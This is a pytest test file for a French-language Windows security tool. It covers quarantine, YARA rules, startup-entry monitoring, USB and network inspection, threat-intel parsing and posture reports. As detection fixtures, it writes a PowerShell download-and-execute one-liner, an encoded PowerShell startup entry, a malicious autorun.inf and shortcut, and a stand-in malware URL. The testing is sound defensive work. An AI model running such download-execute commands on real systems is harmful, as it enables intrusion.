import io
import zipfile
from pathlib import Path

import pytest

from saintlambert import alerts, config, persistence, quarantine, updater
from saintlambert.analyzer import Analyzer
from saintlambert.heuristics import check_header, check_name
from saintlambert.yara_engine import YaraEngine
from saintlambert.paths import BUILTIN_RULES_DIR


# ---------------------------------------------------------------- quarantaine
def test_quarantine_roundtrip(tmp_path):
    f = tmp_path / "facture.pdf.exe"
    data = b"MZ" + bytes(range(256)) * 5000
    f.write_bytes(data)
    item = quarantine.quarantine_file(f, "test")
    assert not f.exists()
    stored = (quarantine.QUAR_DIR / f"{item.id}.slq").read_bytes()
    assert stored != data and len(stored) == len(data)          # brouillé, même taille
    assert item.id in {i.id for i in quarantine.list_items()}
    f.write_bytes(b"autre")                                       # un fichier occupe déjà la place
    dest = quarantine.restore(item.id)
    assert dest.name == "facture.pdf (restauré 1).exe"
    assert dest.read_bytes() == data
    assert quarantine.get(item.id) is None


def test_quarantine_missing_file(tmp_path):
    with pytest.raises(FileNotFoundError):
        quarantine.quarantine_file(tmp_path / "absent.exe", "test")


# ---------------------------------------------------------------- heuristiques
def test_heuristics(tmp_path):
    assert check_name(Path("facture.pdf.exe"))
    assert check_name(Path("photo\u202egnp.exe"))
    assert not check_name(Path("setup.exe"))
    fake = tmp_path / "photo.jpg"
    fake.write_bytes(b"MZ\x90\x00")
    assert check_header(fake)
    real = tmp_path / "vrai.jpg"
    real.write_bytes(b"\xff\xd8\xff\xe0")
    assert not check_header(real)


# ---------------------------------------------------------------- YARA
def test_builtin_rules(tmp_path):
    eng = YaraEngine([BUILTIN_RULES_DIR])
    assert eng.available, eng.error
    s = tmp_path / "s.ps1"
    s.write_text('$c=New-Object Net.WebClient; IEX $c.DownloadString("http://x")')
    assert any(h.rule == "PowerShell_Download_Execute" for h in eng.scan(s))


def test_community_score_filter(tmp_path):
    d = tmp_path / "community"
    d.mkdir()
    (d / "c.yar").write_text(
        'rule Faible { meta: score = 40 strings: $a = "MARQUEUR" condition: $a }\n'
        'rule Forte { meta: score = 90 description = "forte" strings: $a = "MARQUEUR" condition: $a }\n')
    f = tmp_path / "x.txt"
    f.write_text("MARQUEUR")
    hits = YaraEngine([d], min_score=60).scan(f)
    assert [h.rule for h in hits] == ["Forte"] and hits[0].severity == "élevée"


# ---------------------------------------------------------------- alertes
def test_alerts_dedupe():
    alerts.clear()
    assert alerts.add("file", "t", "m", "abc", {"path": "x"})
    assert not alerts.add("file", "t", "m", "abc", {"path": "x"})
    assert alerts.count() == 1
    a = alerts.pending()[0]
    alerts.resolve(a["id"])
    assert alerts.count() == 0


# ---------------------------------------------------------------- démarrage
def _e(key, cat, cmd, name="x"):
    return persistence.Entry(key, cat, name, cmd, "loc")


def test_persistence_detection(monkeypatch):
    persistence.BASELINE_FILE.unlink(missing_ok=True)
    current = [_e("run|a", "run", "a.exe"), _e("service|svc", "service", r"C:\Windows\system32\svchost.exe -k x")]
    monkeypatch.setattr(persistence, "collect", lambda include_slow=True: list(current))
    found, created = persistence.check()
    assert created and found == []                                        # premier passage : référence
    current += [_e("run|b", "run", "powershell -enc AAA"),                  # nouvel ajout -> signalé
                _e("service|win", "service", r"C:\Windows\system32\new.exe"),  # service Windows -> silencieux
                _e("task|\\t", "task", "t.exe")]
    current[0] = _e("run|a", "run", "a-modifie.exe")                       # Run modifié -> signalé
    found, created = persistence.check()
    keys = sorted(e.key for e in found)
    assert keys == ["run|a", "run|b", "task|\\t"]
    persistence.allow(next(e for e in found if e.key == "run|b"))
    found, _ = persistence.check()
    assert "run|b" not in {e.key for e in found}


def test_trusted_location():
    assert _e("service|s", "service", r'"C:\Windows\System32\svchost.exe" -k').trusted_location
    assert not _e("service|s", "service", r"C:\Users\x\AppData\evil.exe").trusted_location
    assert not _e("run|r", "run", r"C:\Windows\System32\rundll32.exe evil.dll").trusted_location


# ---------------------------------------------------------------- mises à jour
def test_version_compare():
    assert updater.version_tuple("v1.10.0") > updater.version_tuple("1.9.9")
    assert updater.version_tuple("1.2.0") == updater.version_tuple("1.2")[:2] + (0,)


def test_install_rules(tmp_path):
    with pytest.raises(RuntimeError):
        updater.install_rules(b"rule cassee { condition: }", "v0")
    assert not updater.RULES_FILE.exists()
    good = b'rule A { meta: score = 70 strings: $a = "A1" condition: $a }\nrule B { condition: false }'
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w") as z:
        z.writestr("packages/core/yara-rules-core.yar", good)
        z.writestr("LICENSE.txt", "x")
    assert updater.install_rules(updater._extract_rules(buf.getvalue()), "v-test") == 2
    assert updater.rules_info()["version"] == "v-test" and not updater.rules_due()
    # Stockées brouillées : un antivirus ne peut pas y reconnaître d'extraits de logiciels malveillants
    stored = updater.RULES_FILE.read_bytes()
    assert b"rule A" not in stored and b"A1" not in stored
    eng = YaraEngine([updater.RULES_FILE.parent])
    assert eng.available and eng.count == 1, eng.error
    f = tmp_path / "x.bin"
    f.write_bytes(b"...A1...")
    assert [h.rule for h in eng.scan(f)] == ["A"]


# ---------------------------------------------------------------- analyseur et configuration
def test_allowlist(tmp_path):
    f = tmp_path / "doc.pdf"
    f.write_bytes(b"MZ\x90\x00programme")
    cfg = dict(config.load(), malwarebazaar_enabled=False, community_rules=False)
    rep = Analyzer(cfg).analyze_file(f)
    assert rep.verdict == "malveillant"
    cfg["allowlist_sha256"] = [rep.sha256]
    assert Analyzer(cfg).analyze_file(f).verdict == "propre"


def test_config_update():
    config.update(lambda c: c.__setitem__("notify_clean", True))
    assert config.load()["notify_clean"] is True
    config.update(lambda c: c.__setitem__("notify_clean", False))


def test_windows_noise_is_trusted(monkeypatch):
    sid = r"\SoftLanding\S-1-5-21-1-2-3-1001" + "\\"
    soft = persistence.Entry(r"task|\softlanding\s-1-5-21\softlandingdeferraltask-{d7aa8c95-9b08-453f-937d-4e292f9e8c1c}",
                             "task", "SoftLandingDeferralTask-{d7aa8c95-9b08-453f-937d-4e292f9e8c1c}",
                             "COM {AF28889E-B0FD-494C-9FB0-D3B058A96B34}", sid, "machine")
    assert soft.trusted_location
    fake = persistence.Entry(r"task|\softlanding\x", "task", "x", r"C:\Users\x\evil.exe", sid, "machine")
    assert not fake.trusted_location                                   # un vrai programme n'est pas couvert
    edge = persistence.Entry("run|hklm\\...\\runonce|msedge_cleanup_{f3017226-fe2a-4295-8bdf-00c3a9a7e4c5}", "run",
                             "msedge_cleanup_{F3017226-FE2A-4295-8BDF-00C3A9A7E4C5}",
                             r'"C:\Program Files (x86)\Microsoft\EdgeWebView\Application\159.0\Installer\setup.exe" --x',
                             r"HKLM\Software\Microsoft\Windows\CurrentVersion\RunOnce", "machine")
    assert edge.trusted_location


def test_guid_rotation_not_new(monkeypatch):
    persistence.BASELINE_FILE.unlink(missing_ok=True)
    g1, g2 = "{11111111-2222-3333-4444-555555555555}", "{aaaaaaaa-bbbb-cccc-dddd-eeeeeeeeeeee}"
    state = {"g": g1}
    monkeypatch.setattr(persistence, "collect", lambda include_slow=True: [
        persistence.Entry(f"task|\\vendor\\updatetask-{state['g']}", "task", f"UpdateTask-{state['g']}", "u.exe", "\\vendor\\")])
    assert persistence.check() == ([], True)
    state["g"] = g2                                                    # même tâche, nouvel identifiant
    assert persistence.check() == ([], False)


# ---------------------------------------------------------------- caméra et micro
def test_privacy_watcher():
    from saintlambert import privacy
    U = privacy.Usage
    state = {"u": [U("webcam", r"C:\Apps\zoom.exe", True, 1000, 1100, False)]}
    w = privacy.Watcher(reader=lambda: list(state["u"]))
    assert w.poll() == []                                              # rien d'allumé au démarrage
    state["u"] = [U("webcam", r"C:\Apps\zoom.exe", True, 2000, 0, True),
                  U("microphone", "MicrosoftTeams_8wekyb3d8bbwe", False, 2500, 0, True)]
    started = w.poll()
    assert sorted(u.name for u in started) == ["MicrosoftTeams", "zoom.exe"]
    assert w.poll() == []                                              # pas de nouvelle alerte tant que rien ne change


def test_privacy_filetime_and_names():
    from saintlambert import privacy
    assert privacy._filetime(0) == 0 and privacy._filetime(None) == 0
    assert abs(privacy._filetime(116444736000000000 + 10_000_000) - 1.0) < 1e-6   # 1 s après 1970
    seen = {}
    privacy._add(seen, privacy.Usage("webcam", r"C:\x\cam.exe", True, 50, 0, False))
    assert seen["webcam|c:\\x\\cam.exe"].in_use
    privacy._add(seen, privacy.Usage("webcam", "jamais", False, 0, 0, False))
    assert len(seen) == 1                                              # jamais utilisé : ignoré


def test_vendor_tasks_trusted():
    # Tâches réelles relevées sur le PC (28/12) : pilote ASUS et mises à jour Edge / Chrome
    asus = persistence.Entry("task|\\asus update checker 2.0", "task", "ASUS Update Checker 2.0",
                             r'"C:\WINDOWS\System32\DriverStore\FileRepository\asussci2.inf_amd64_9dcd\ASUSSoftwareManager\AsusUpdateChecker.exe"',
                             "\\", "machine")
    edge = persistence.Entry("task|\\microsoftedgeupdatetaskmachineua{*}", "task",
                             "MicrosoftEdgeUpdateTaskMachineUA{05163D19-3865-43E4-BAD5-5B772EBEDD19}",
                             r"C:\Program Files (x86)\Microsoft\EdgeUpdate\MicrosoftEdgeUpdate.exe /ua", "\\", "machine")
    google = persistence.Entry("task|\\googlesystem\\googleupdater\\x", "task", "GoogleUpdaterTaskSystem160.0.8193.0{x}",
                               r'"C:\Program Files (x86)\Google\GoogleUpdater\160.0.8193.0\updater.exe" --wake', "\\", "machine")
    fake = persistence.Entry("task|\\microsoftedgeupdatetaskmachinecore", "task", "MicrosoftEdgeUpdateTaskMachineCore",
                             r"C:\Users\x\AppData\Local\Temp\evil.exe", "\\", "machine")
    assert asus.trusted_location and edge.trusted_location and google.trusted_location
    assert not fake.trusted_location          # un faux nom ne suffit pas : l'emplacement compte


def test_incompatible_rules_dropped():
    # Une règle utilisant un champ absent de ce YARA ne doit pas faire rejeter tout le paquet
    text = ('import "pe"\n'
            'rule Bonne1 { strings: $a = "AAA111" condition: $a }\n'
            'rule Cassee : tag\n{\n  meta:\n    score = 80\n  condition:\n    pe.champ_qui_n_existe_pas > 0\n}\n'
            'rule Bonne2 { strings: $b = "BBB222" condition: $b }\n'
            'private rule Cassee2 { condition: pe.autre_champ_absent == 1 }\n')
    compiled, cleaned, dropped = updater.compile_tolerant(text)
    assert sorted(dropped) == ["Cassee", "Cassee2"]
    assert sorted(r.identifier for r in compiled) == ["Bonne1", "Bonne2"]
    assert "Bonne2" in cleaned and "Cassee" not in cleaned


def test_incompatible_rules_realistic_layout():
    # Mise en page proche de YARA-Forge : en-tête, lignes vides, indentation, accolade sur sa propre ligne
    text = '''/*
 * YARA-Forge core
 */
import "pe"
import "math"

rule SIGNATURE_BASE_Bonne : FILE {
   meta:
      description = "ok"
      score = 75
   strings:
      $a = "BONNE-UN" ascii
   condition:
      $a
}


rule ELASTIC_Cassee : FILE
{
   meta:
      score = 80
   condition:
      uint16(0) == 0x5a4d and pe.number_of_signatures_absent == 0
}

   private rule Aide
{
   condition: true
}

rule DITEKSHEN_Cassee_aussi {
   condition:
      for any i in (0 .. pe.number_of_signatures_absent) : ( true )
}

rule Bonne_deux { strings: $b = "BONNE-DEUX" condition: $b and Aide }
'''
    compiled, cleaned, dropped = updater.compile_tolerant(text)
    assert sorted(dropped) == ["DITEKSHEN_Cassee_aussi", "ELASTIC_Cassee"]
    assert sorted(r.identifier for r in compiled) == ["Aide", "Bonne_deux", "SIGNATURE_BASE_Bonne"]


# ---------------------------------------------------------------- DNS4EU
def test_dns_mode_detection():
    from saintlambert import dns_protect as d
    assert d.detect_mode([]) == "box"
    assert d.detect_mode(["192.168.1.1"]) == "box"
    assert d.detect_mode(["86.54.11.1", "86.54.11.201"]) == "protective"
    assert d.detect_mode(["86.54.11.13"]) == "noads"
    assert d.detect_mode(["86.54.11.1", "8.8.8.8"]) == "box"          # mélange : pas une protection complète


def test_dns_steps_and_restore():
    from saintlambert import dns_protect as d
    wifi = d.Adapter("Wi-Fi", "Intel", 12, "Up", ["192.168.1.1"], [], "", "")
    eth = d.Adapter("Ethernet", "Realtek", 7, "Disconnected", ["1.1.1.1"], [], "1.1.1.1,1.0.0.1", "")
    steps = d.apply_steps("protective", [wifi, eth])
    cmds = " ".join(c for _, c in steps)
    assert "-InterfaceIndex 12" in cmds and "-InterfaceIndex 7" in cmds
    assert "'2a13:1001::86:54:11:1'" in cmds and "protective.joindns4.eu" in cmds   # IPv6 et DoH inclus
    backup = {"12": {"static4": "", "static6": ""}, "7": {"static4": "1.1.1.1,1.0.0.1", "static6": ""}}
    rest = dict((lbl, c) for lbl, c in d.restore_steps([wifi, eth], backup))
    assert any("-InterfaceIndex 12 -ResetServerAddresses" in c for c in rest.values())          # box : automatique
    assert any("-InterfaceIndex 7 -ServerAddresses @('1.1.1.1', '1.0.0.1')" in c for c in rest.values())  # réglage manuel conservé


# ---------------------------------------------------------------- 1.5 : bilan de sécurité
def _good_raw():
    return {
        "edition": "Core", "product": "Windows 11 Famille", "display_version": "25H2", "build": "26200", "ubr": 7462,
        "defender": {"mode": "Normal", "realtime": True, "tamper": True, "sig_age": 0},
        "hvci_running": True, "hvci_enabled": 1, "lsa_ppl": 2, "firmware": 2, "secureboot": 1, "bitlocker": 1,
        "firewall": [{"name": "Domain", "enabled": "True"}, {"name": "Private", "enabled": "True"},
                     {"name": "Public", "enabled": "True"}],
        "uac": {"lua": 1, "admin": 5, "user": 3, "secure": 1}, "user_is_admin": False, "smartscreen": "Warn",
        "wu_last": "2026-12-20T10:00:00Z", "reboot_pending": False, "dns_mode": "protective",
        "software": {"count": 0, "names": []},
        "rdp_deny": 1, "ra_allow": 0, "listen": [{"port": 135, "name": "svchost"}], "lockout": "10",
        "hosts": [], "proxy": {"enable": 0, "server": "", "pac": ""}, "winhttp": "Direct access (no proxy server).",
        "wu_drivers": [], "maker": "ASUSTeK COMPUTER INC.",
        "gpus": [{"name": "Intel(R) UHD Graphics", "version": "31.0.101.2146", "vendor": "Intel Corporation",
                  "date": "2026-11-20"}, {"name": "Microsoft Basic Display Adapter", "date": "2006-06-21"}],
        "bios": {"version": "FX706LI.310", "date": "2025-06-15"},
    }


def test_posture_all_good():
    from datetime import datetime, timezone
    from saintlambert import posture as p
    rep = p.evaluate(_good_raw(), datetime(2027, 1, 1, tzinfo=timezone.utc))
    assert [c.id for c in rep.checks] == list(p.ORDER)
    assert all(c.status == p.OK for c in rep.checks), [(c.id, c.status, c.detail) for c in rep.checks if c.status != p.OK]
    assert rep.score == (16, 16)


def test_posture_problems_detected():
    from datetime import datetime, timezone
    from saintlambert import posture as p
    raw = _good_raw()
    raw.update({"firewall": [{"name": "Public", "enabled": "False"}, {"name": "Private", "enabled": "True"}],
                "uac": {"lua": 1, "admin": 0, "secure": 1}, "user_is_admin": True, "hvci_running": False,
                "hvci_enabled": 0, "secureboot": 0, "bitlocker": 2, "smartscreen": "Off", "dns_mode": "box",
                "wu_last": "2026-10-01T10:00:00Z", "lsa_ppl": None,
                "software": {"count": 4, "names": ["A", "B", "C", "D"]}})
    raw["defender"]["sig_age"] = 5
    rep = p.evaluate(raw, datetime(2027, 1, 1, tzinfo=timezone.utc))
    st = {c.id: c.status for c in rep.checks}
    assert st == {"defender": p.WARN, "updates": p.BAD, "software": p.WARN, "firewall": p.BAD, "uac": p.WARN, "account": p.WARN,
                  "remote": p.OK, "lockout": p.OK, "hijack": p.OK, "hvci": p.BAD, "lsa": p.WARN, "secureboot": p.BAD, "bitlocker": p.BAD, "smartscreen": p.BAD,
                  "dns": p.WARN, "drivers": p.OK}
    assert "public" in rep.get("firewall").detail and rep.get("firewall").action == "firewall"
    assert rep.get("bitlocker").action == "open:ms-settings:deviceencryption"      # Windows Famille
    assert rep.get("dns").action == "page:network"
    raw["edition"] = "Professional"
    assert "BitLocker" in p.evaluate(raw).get("bitlocker").action


def test_posture_special_cases():
    from datetime import datetime, timezone
    from saintlambert import posture as p
    now = datetime(2027, 1, 1, tzinfo=timezone.utc)
    raw = _good_raw()
    raw.update({"reboot_pending": True, "bitlocker": 8, "hvci_running": False, "hvci_enabled": 1,
                "firewall": [{"name": "Public", "enabled": "False"}], "fw_products": ["Pare-feu Windows", "ZoneAlarm"]})
    rep = p.evaluate(raw, now)
    assert rep.get("updates").status == p.WARN and "Redémarrage" in rep.get("updates").detail
    assert rep.get("bitlocker").status == p.WARN            # chiffré mais pas activé (clé non protégée)
    assert rep.get("hvci").status == p.WARN                 # activée, redémarrage requis
    assert rep.get("firewall").status == p.OK               # pare-feu tiers déclaré
    assert p.evaluate({"uac": {"lua": 0}}, now).get("uac").status == p.BAD
    empty = p.evaluate({}, now)
    assert empty.get("secureboot").status == p.UNKNOWN and empty.get("software").status == p.UNKNOWN
    assert empty.score[1] < 16   # inconnu : hors du score


def test_posture_regressions_and_alert_closing():
    from datetime import datetime, timezone
    from saintlambert import alerts
    from saintlambert import posture as p
    now = datetime(2027, 1, 1, tzinfo=timezone.utc)
    before = p.evaluate(_good_raw(), now)
    raw = _good_raw()
    raw["firewall"] = [{"name": "Public", "enabled": "False"}]
    raw["user_is_admin"] = True            # non surveillé : pas d'alerte
    after = p.evaluate(raw, now)
    assert [c.id for c in p.regressions(before, after)] == ["firewall"]
    assert p.regressions(None, after) == []                # premier bilan : pas d'alerte en rafale
    assert p.regressions(after, after) == []               # déjà signalé : pas de répétition
    p.save(after)
    assert p.last_report().get("firewall").status == p.BAD
    alerts.clear()
    alerts.add("posture", "Sécurité : Pare-feu", "coupé", "firewall|bad|1", {"check": after.get("firewall").to_dict()})
    assert p.close_fixed_alerts(after) == 0 and alerts.count() == 1
    assert p.close_fixed_alerts(before) == 1 and alerts.count() == 0


def test_posture_windows11_name():
    from saintlambert import posture as p
    raw = _good_raw(); raw.update({"product": "Windows 10 Home", "build": "26300"})
    assert p.evaluate(raw).windows == "Windows 11 Home 25H2"
    raw["build"] = "19045"
    assert p.evaluate(raw).windows.startswith("Windows 10")


# ---------------------------------------------------------------- 1.6 : logiciels (winget) et clés USB
WINGET_SAMPLE = (
    "   - \r   \\ \r   | \r"
    "Nom                          ID                           Version       Disponible    Source\n"
    "--------------------------------------------------------------------------------------------\n"
    "Mozilla Firefox (x64 fr)     Mozilla.Firefox.fr           133.0.3       134.0         winget\n"
    "7-Zip 24.08 (x64)            7zip.7zip                    24.08         24.09         winget\n"
    "Microsoft Visual C++ 2015-2… Microsoft.VCRedist.2015+.x64 14.38.33135.0 14.42.34433.0 winget\n"
    "3 mises à niveau disponibles.\n"
    "\n"
    "Les packages suivants ont une mise à niveau disponible, mais nécessitent un ciblage explicite :\n"
    "Nom           ID               Version   Disponible  Source\n"
    "-----------------------------------------------------------\n"
    "Discord       Discord.Discord  1.0.9170  1.0.9175    winget\n"
)


def test_winget_table_parsing():
    from saintlambert import software as s
    pkgs = s.parse_table(WINGET_SAMPLE)
    assert [k.id for k in pkgs] == ["Mozilla.Firefox.fr", "7zip.7zip", "Microsoft.VCRedist.2015+.x64"]
    assert pkgs[0].version == "133.0.3" and pkgs[0].available == "134.0" and pkgs[0].source == "winget"
    assert pkgs[2].name.endswith("…") and not pkgs[2].truncated
    assert s.parse_table("Aucune mise à niveau disponible.") == []
    english = ("Name    Id          Version Available Source\n"
               "--------------------------------------------\n"
               "Git     Git.Git     2.46.0  2.47.1    winget\n"
               "1 upgrades available.\n")
    assert [(k.id, k.available) for k in s.parse_table(english)] == [("Git.Git", "2.47.1")]


def test_usb_drive_watcher():
    from saintlambert import usb_watch as u
    w = u.DriveWatcher(initial={"C": 3, "D": 5})
    assert w.poll({"C": 3, "D": 5}) == []
    assert w.poll({"C": 3, "D": 5, "E": 2, "Z": 4}) == ["E"]        # clé USB oui, lecteur réseau non
    assert w.poll({"C": 3, "D": 5, "E": 2}) == []                   # déjà signalée
    assert w.poll({"C": 3, "D": 5}) == []                           # retirée…
    assert w.poll({"C": 3, "D": 5, "E": 2, "F": 3}) == ["E", "F"]   # … rebranchée + disque USB


def test_usb_inspection(tmp_path):
    from saintlambert import usb_watch as u
    root = tmp_path / "cle"
    (root / ".fichiers").mkdir(parents=True)                  # dossier caché (vers USB)
    import os
    if os.name == "nt":                                        # sous Windows, « caché » est un attribut du fichier
        import ctypes
        ctypes.windll.kernel32.SetFileAttributesW(str(root / ".fichiers"), 0x2)
    (root / ".fichiers" / "photo.jpg").write_bytes(b"\xff\xd8\xff")
    (root / "autorun.inf").write_text("[autorun]\nopen=setup.exe\n")
    (root / "Documents.lnk").write_bytes(b"L\x00\x00\x00" + "C:\\Windows\\System32\\cmd.exe /c start".encode("utf-16-le"))
    (root / "Vacances.lnk").write_bytes(b"L\x00\x00\x00" + "D:\\Vacances".encode("utf-16-le"))
    (root / "setup.exe").write_bytes(b"MZ" + b"\x00" * 100)
    (root / "notes.txt").write_text("rien")
    res = u.inspect(root)
    found = {p.split("/")[-1].split("\\")[-1]: (sev, msg) for p, sev, msg in res.findings}
    assert found["autorun.inf"][0] == "élevée"
    assert found["Documents.lnk"][0] == "élevée" and "cmd.exe" in found["Documents.lnk"][1]
    assert found["Vacances.lnk"][0] == "moyenne"                # raccourci + dossier caché
    assert {p.name for p in res.risky} == {"autorun.inf", "Documents.lnk", "Vacances.lnk", "setup.exe"}
    assert res.files_seen == 6 and not res.truncated


# ---------------------------------------------------------------- 1.7 : réseau et liens
def test_network_public_ip_filter():
    from saintlambert import network_watch as n
    assert n.is_public("151.101.1.140") and n.is_public("2a00:1450:4007:80e::200e")
    assert not any(n.is_public(ip) for ip in ("127.0.0.1", "192.168.1.10", "10.0.0.5", "172.17.0.2",
                                               "::1", "fe80::1%12", "224.0.0.251", "0.0.0.0", "::ffff:192.168.1.1"))


def test_network_learning_and_alerts(monkeypatch):
    import time as _t
    from saintlambert import network_watch as n
    # Signature simulée (sous Windows, la vraie vérification trouverait des fichiers inexistants)
    monkeypatch.setattr(n, "signatures", lambda paths: {p: ("Temp" not in p, "Éditeur") for p in paths})
    n.BASELINE_FILE.unlink(missing_ok=True)
    intel = {"ips": {"185.220.101.7": {"malware": "AsyncRAT", "source": "ThreatFox"}}}
    firefox = n.Conn(1, r"C:\Program Files\Mozilla Firefox\firefox.exe", "151.101.1.140", 443)
    bad = n.Conn(2, r"C:\Users\Asus\AppData\Local\Temp\x.exe", "185.220.101.7", 8080)
    # Apprentissage : rien n'est signalé… sauf le serveur malveillant connu
    ev = n.check([firefox, bad], intel=intel, alerted_ips=set())
    assert [e.kind for e in ev] == ["bad_ip"] and ev[0].intel["malware"] == "AsyncRAT"
    assert {p["path"] for p in n.programs()} == {firefox.exe, bad.exe}
    # Fin de l'apprentissage
    n._update(lambda d: d.update(started=_t.time() - 25 * 3600))
    unsigned = n.Conn(3, r"C:\Users\Asus\AppData\Local\Temp\new.exe", "8.8.4.4", 443)      # « Temp » : non signé
    signed = n.Conn(4, r"C:\Program Files\Outil\outil.exe", "8.8.8.8", 443)
    windows = n.Conn(5, r"C:\Windows\System32\svchost.exe", "8.8.8.8", 443)
    ev = n.check([firefox, unsigned, signed, windows], only_unsigned=True)
    assert [(e.kind, e.conn.exe) for e in ev] == [("new_program", unsigned.exe)]
    assert n.check([unsigned], only_unsigned=True) == []                        # déjà signalé : pas de répétition
    strict = n.Conn(6, r"C:\Program Files\Autre\autre.exe", "8.8.8.8", 443)
    assert [e.conn.exe for e in n.check([strict], only_unsigned=False)] == [strict.exe]
    assert n.decide("", {}, False, False, True) == "ignore"                     # processus système illisible


def test_network_firewall_commands():
    from saintlambert import network_watch as n
    exe = r"C:\Users\Asus\AppData\Local\Temp\l'outil.exe"
    (_, cmd), = n.block_steps(exe)
    assert "New-NetFirewallRule" in cmd and "-Direction Outbound" in cmd and "-Action Block" in cmd
    assert "'C:\\Users\\Asus\\AppData\\Local\\Temp\\l''outil.exe'" in cmd          # apostrophe échappée
    (_, un), = n.unblock_steps(exe)
    assert "Remove-NetFirewallRule" in un and n.rule_name(exe) in un.replace("''", "'")


def test_threat_lists_parsing():
    from saintlambert import threat_intel as t
    feodo = "# commentaire\n162.243.103.246\n\n178.62.3.223\npas-une-ip\n"
    assert set(t.parse_feodo(feodo)) == {"162.243.103.246", "178.62.3.223"}
    tf = {"query_status": "ok", "data": [
        {"ioc": "185.220.101.7:8080", "ioc_type": "ip:port", "malware_printable": "AsyncRAT", "confidence_level": 100},
        {"ioc": "[2001:db8::1]:443", "ioc_type": "ip:port", "malware_printable": "Cobalt Strike", "confidence_level": 75},
        {"ioc": "evil.example", "ioc_type": "domain", "confidence_level": 100},
        {"ioc": "1.2.3.4:80", "ioc_type": "ip:port", "confidence_level": 10}]}
    ips = t.parse_threatfox(tf)
    assert set(ips) == {"185.220.101.7", "2001:db8::1"} and ips["185.220.101.7"]["malware"] == "AsyncRAT"
    assert t.parse_threatfox({"query_status": "no_result", "data": "Your search did not yield any results"}) == {}


def test_urlhaus_link_check(monkeypatch):
    from saintlambert import threat_intel as t
    t.URL_CACHE_FILE.unlink(missing_ok=True)
    replies = {
        "http://evil.example/payload.exe": {"query_status": "ok", "threat": "malware_download", "url_status": "online",
                                            "tags": ["AgentTesla"], "urlhaus_reference": "https://urlhaus.abuse.ch/url/1/"},
    }
    calls = []

    def fake_post(endpoint, data, key, timeout=15):
        calls.append((endpoint, data))
        if endpoint == t.URLHAUS_URL:
            return replies.get(data["url"], {"query_status": "no_results"})
        if data["host"] == "github.com":
            return {"query_status": "ok", "url_count": "812",
                    "urls": [{"url_status": "online"}, {"url_status": "offline"}]}
        return {"query_status": "no_results"}
    monkeypatch.setattr(t, "_post", fake_post)
    v = t.check_url("http://evil.example/payload.exe", "clé")
    assert v.is_bad and "AgentTesla" in v.detail and "en ligne" in v.detail
    assert t.check_url("evil.example/payload.exe", "clé").is_bad                   # « http:// » ajouté
    n = len(calls)
    assert t.check_url("http://evil.example/payload.exe", "clé").is_bad and len(calls) == n     # cache
    gh = t.check_url("https://github.com/quelquun/outil/releases/x.zip", "clé")
    assert gh.status == "suspect" and not gh.is_bad                               # site partagé : prudence seulement
    exact = t.check_url("https://github.com/quelquun/outil/releases/x.zip", "clé", host_fallback=False)
    assert exact.status == "inconnu"                                              # téléchargements : lien exact seulement
    assert t.check_url("https://ok.example/", "").status == "désactivé"
    assert t.check_url("pas une adresse", "clé").status == "erreur"


def test_network_display_names():
    from saintlambert import network_watch as n
    assert n.Conn(1, "", "2607:6bc0::10", 443).destination == "[2607:6bc0::10]:443"
    assert n.Conn(1, "", "86.54.11.1", 443).destination == "86.54.11.1:443"
    assert n.Conn(2592, "", "86.54.11.1", 443, image="svchost.exe").name == "svchost.exe (système)"
    assert n.Conn(7, "", "1.1.1.1", 443).name == "processus 7"
    assert n.Conn(8, r"C:\Program Files\Google\Chrome\Application\chrome.exe", "1.1.1.1", 443).name == "chrome.exe"


# ---------------------------------------------------------------- 1.8 : rapport hebdomadaire
def test_report_schedule():
    from datetime import datetime
    from saintlambert import report as r
    mon_10 = datetime(2027, 1, 4, 10, 0)          # lundi 4 janvier, 10 h
    assert r.last_slot(mon_10, 0, 9) == datetime(2027, 1, 4, 9, 0)
    assert r.last_slot(datetime(2027, 1, 4, 8, 0), 0, 9) == datetime(2026, 12, 28, 9, 0)
    assert r.last_slot(datetime(2027, 1, 7, 15, 0), 0, 9) == datetime(2027, 1, 4, 9, 0)   # jeudi
    last_week = datetime(2026, 12, 28, 9, 5).timestamp()
    assert r.due(mon_10, last_week)                                   # lundi : rapport dû
    assert not r.due(mon_10, datetime(2027, 1, 4, 9, 30).timestamp())  # déjà fait ce lundi
    assert r.due(datetime(2027, 1, 6, 18, 0), last_week)             # PC éteint lundi : rattrapé mercredi
    assert not r.due(mon_10, None)                                    # première installation : on attend


def test_weekly_report_content():
    import time as _t
    from saintlambert import alerts, journal, logs, report
    from saintlambert import posture as p
    journal.EVENTS_FILE.unlink(missing_ok=True)
    logs.REPORTS_FILE.unlink(missing_ok=True)
    now = _t.strftime("%Y-%m-%d %H:%M:%S")
    logs.save_report({"path": r"C:\\Users\\Asus\\Downloads\\facture.pdf.exe", "date": now, "verdict": "malveillant",
                      "findings": [{"source": "Heuristique", "severity": "élevée", "detail": "double extension"}]})
    logs.save_report({"path": r"C:\\Users\\Asus\\Downloads\\photo.jpg", "date": now, "verdict": "propre", "findings": []})
    alerts.clear()
    alerts.add("file", "Fichier dangereux : facture.pdf.exe", "double extension", "k1",
               {"path": "x", "verdict": "malveillant", "sha256": "", "findings": []})
    journal.record("usb", "« CLE » (E:)", files=120, checked=3, problems=0, threats=[])
    journal.record("logiciel", "7-Zip (24.08 → 24.09)", id="7zip.7zip", ok=True, message="Mis à jour")
    p.save(p.evaluate(_good_raw()))
    d = report.collect(_t.time() - 7 * 86400, _t.time() + 1)
    assert d["analyses"]["total"] == 2 and d["analyses"]["malveillant"] == 1
    assert len(d["alerts"]) == 1 and d["alerts"][0]["verdict"] == "malveillant"
    assert len(d["usb"]) == 1 and d["posture"]["score"] == (16, 16)
    assert report.headline(d)[0].startswith("Semaine agitée")
    html_text = report.render_html(d)
    for part in ("Bilan de sécurité : 16 / 16", "facture.pdf.exe", "Clés USB", "7-Zip", "Réseau"):
        assert part in html_text, part
    assert "<script" not in html_text
    # Une semaine vide reste lisible
    empty = report.collect(0, 1)
    assert report.headline(empty)[0] in ("Semaine calme : rien à signaler", "Semaine calme, 0 point à regarder") \
        or "Semaine calme" in report.headline(empty)[0]
    path = report.generate(days=7)
    assert path.exists() and path.read_text(encoding="utf-8").startswith("<!DOCTYPE html>")
    assert report.state()["last"] > 0


def test_report_software_point_is_fresh():
    from saintlambert import report
    from saintlambert import posture as p
    raw = _good_raw(); raw["software"] = {"count": 9, "names": ["A"]}
    rep = p.evaluate(raw)
    d = {"posture": {"score": rep.score, "issues": [c.to_dict() for c in rep.checks if c.status != p.OK]},
         "software_pending": [{"name": "B", "version": "1", "available": "2"}]}
    report._refresh_software_check(d)
